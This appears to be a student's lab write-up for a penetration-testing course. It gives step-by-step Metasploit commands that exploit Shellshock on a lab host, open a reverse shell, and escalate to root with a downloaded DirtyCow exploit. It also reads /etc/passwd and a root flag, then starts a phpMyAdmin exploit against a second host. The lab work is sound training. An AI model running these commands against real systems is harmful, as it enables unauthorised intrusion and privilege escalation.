# Lab 11.1 - Metasploit
## METASPLOITING CUPCAKE (Revisiting Cupcake)

* In kali open two terminal windows
```
* Terminal Window 1
mkdir week11
cd week11
ping 10.0.5.23
sudo nmap -sS -vvv 10.0.5.23
sudo nmap -sC -sV 10.0.5.23 -p 22,80
```
```
* Terminal Window 2
cd week11
curl http://10.0.5.23
curl http://10.0.5.23/cgi-bin/status
```
* Googled Apache version
* https://www.exploit-db.com/exploits/34900
```
* Terminal Window 3
sudo msfconsole
use exploit/multi/http/apache_mod_cgi_bash_env_exec
show options
set RHOSTS 10.0.5.23
set TARGETURI /cgi-bin/status
show payloads
ip a
set LHOST wg0
set LPORT 443
exploit
background
sessions -i
sessions -i 1
getuid
shell
id
pwd
```
*https://blog.ropnop.com/upgrading-simple-shells-to-fully-interactive-ttys#method-1-python-pty-module
```
* Terminal Window 3 (in metasploit)
python -c 'import pty; pty.spawn("/bin/bash")'
pwd
cat /etc/passwd
uname -a
```
https://github.com/firefart/dirtycow
```
* Terminal Window 2
wget https://raw.githubusercontent.com/Firefart/dirtycow/master/dirty.c
ls
```
```
* Terminal Window 3
^c, y, you should now be in meterpreter again
upload /home/champuser/week11/dirty.c /tmp/dirty.c
shell
python -c 'import pty; pty.spawn("/bin/bash")'
cd /tmp
ls
gcc dirty.c -o exploit -lcrypt -lpthread
ls
chmod +x exploit
./exploit
^c, y
shell
python -c 'import pty; pty.spawn("/bin/bash")'
su firefart
id
cd /root
ls
cat root-flag.txt
ls /home
```

Deliverable 1.  A screenshot showing your session information from your foothold session and optionally, a screenshot showing your root shell.

<img width="554" alt="Deliverable 1" src="https://user-images.githubusercontent.com/60114072/204107077-a2e2ff6d-63c2-45bc-aac8-d35a26f1dc31.png">

## Another Target

```
* Terminal Window 1
cd week11
sudo nmap 10.0.5.28 -sV -sC
```
* Only port 80 is open
* Apache httpd 2.4.52 is running on port 80
* https://httpd.apache.org/download.cgi
* Apache httpd 2.4.52 is the latest version of http
```
* Terminal Window 2
cd week11
curl http://10.0.5.28/phpmyadmin
```

* Went to exploitDB, found the following exploit 
* https://www.exploit-db.com/exploits/50457
* In kali
```
* Terminal Window 3
cd week11
sudo msfconsole
search phpmyadmin
info 6
```

* info 6 screenshot

```
* Terminal Window 3
use 6
show options
set USERNAME gandalf
set PASSWORD gandalfthewhite
set RHOSTS 10.0.5.28
set TARGETURI /phpmyadmin/index.php
set LHOST 10.0.99.40 (do ip a in another terminal window, user wg0 address)
save
exploit
```

